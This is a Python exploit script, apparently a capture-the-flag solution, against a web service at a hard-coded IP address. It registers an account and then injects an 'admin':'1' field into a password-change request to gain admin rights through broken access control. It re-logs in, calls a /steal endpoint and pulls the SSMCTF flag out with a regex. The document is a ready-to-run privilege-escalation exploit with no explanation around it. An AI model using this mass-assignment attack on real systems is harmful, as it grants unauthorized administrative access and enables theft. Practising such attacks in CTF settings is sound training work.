import requests
import re

#login
url = 'http://34.124.170.181:17849/register'
data = {
    "username": "user",
    "password": "justauser#"
    }

session = requests.Session()
r = session.post(url, data = data)

#change password and conduct broken access control
url = 'http://34.124.170.181:17849/password'
data = {
    "password": "justauser#",
    "admin": "1"
}

session.post(url, data = data)

#logout to reset admin details
url = 'http://34.124.170.181:17849/logout'
session.get(url)

#login back again
url = 'http://34.124.170.181:17849/login'
data = {
    "username": "user",
    "password": "justauser#"
    }

session = requests.Session()
r = session.post(url, data = data)

#steal treasure
url = 'http://34.124.170.181:17849/steal'
r = session.get(url)

#receive treasure 
url = 'http://34.124.170.181:17849/treasure'
response = session.get(url)
flag = re.findall('SSMCTF{.*}', response.text)
print(flag)
